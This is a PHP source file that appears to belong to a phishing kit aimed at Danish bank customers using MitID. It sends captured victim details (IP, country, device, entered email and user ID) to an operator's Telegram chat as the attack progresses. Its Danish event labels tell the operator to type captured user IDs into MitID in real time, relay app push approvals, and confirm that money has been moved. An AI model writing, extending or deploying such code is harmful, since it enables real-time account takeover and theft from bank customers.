<?php
declare(strict_types=1);

function tg_call(string $method, array $params): ?array
{
    if (!TG_ENABLED || BOT_TOKEN === '' || CHAT_ID === '') { return null; }
    $ch = curl_init('https://api.telegram.org/bot' . BOT_TOKEN . '/' . $method);
    curl_setopt_array($ch, [
        CURLOPT_POST => true, CURLOPT_POSTFIELDS => $params, CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => TG_TIMEOUT, CURLOPT_CONNECTTIMEOUT => 4,
    ]);
    $res = curl_exec($ch);
    $err = curl_error($ch);
    curl_close($ch);
    if ($res === false) { log_event('tg_error', ['msg' => $err]); return null; }
    $json = json_decode((string) $res, true);
    if (!is_array($json) || ($json['ok'] ?? false) !== true) {
        log_event('tg_error', ['msg' => substr((string) $res, 0, 250)]);
        return null;
    }
    $result = $json['result'] ?? [];
    return is_array($result) ? $result : [];
}

function tg_raw(string $html): void
{
    tg_call('sendMessage', [
        'chat_id' => CHAT_ID, 'text' => $html, 'parse_mode' => 'HTML',
        'disable_web_page_preview' => 'true',
    ]);
}

function tg_header(array $s, string $title): string
{
    return implode("\n", [
        '<b>' . $title . '</b>',
        '🆔 <code>' . e(substr((string) ($s['id'] ?? ''), 0, 8)) . '</code>',
        '🌐 ' . e((string) ($s['ip'] ?? '-')) . ' · ' . e((string) ($s['country'] ?? '-')),
        '📱 ' . e((string) ($s['device'] ?? '-')),
        '🕒 ' . dk_time($s['last_seen'] ?? null),
        '📍 ' . e(stage_label((string) ($s['stage'] ?? '-'))),
    ]);
}

function tg_event(string $type, array $s, array $ctx = []): void
{
    $title = match ($type) {
        'visit'      => '👀 Nyt besøg',
        'email'      => '📧 E-mail indtastet',
        'mitid_user' => '🔑 Bruger-ID fanget — skriv det i MitID nu',
        'app_push'   => '📲 Godkendelse sendt til appen',
        'push_again' => '🔁 Kunden beder om fornyet godkendelse',
        'approved'   => '👍 Godkendt i appen',
        'transfer'   => '💰 Underskrevet — pengene er flyttet',
        'bank_view'  => '📄 Bankbesked åbnet',
        'error'      => '⚠️ Fejl',
        default      => 'ℹ️ ' . $type,
    };
    $msg = tg_header($s, $title);
    foreach ($ctx as $k => $v) {
        $msg .= "\n• <i>" . e((string) $k) . '</i>: <code>' . e((string) $v) . '</code>';
    }
    tg_raw($msg);
}

function tg_find(string $short): ?array
{
    $short = strtolower(trim($short));
    if (!preg_match('/^[a-f0-9]{4,32}$/', $short)) { return null; }
    foreach (sess_all() as $s) {
        if (str_starts_with((string) $s['id'], $short)) { return $s; }
    }
    return null;
}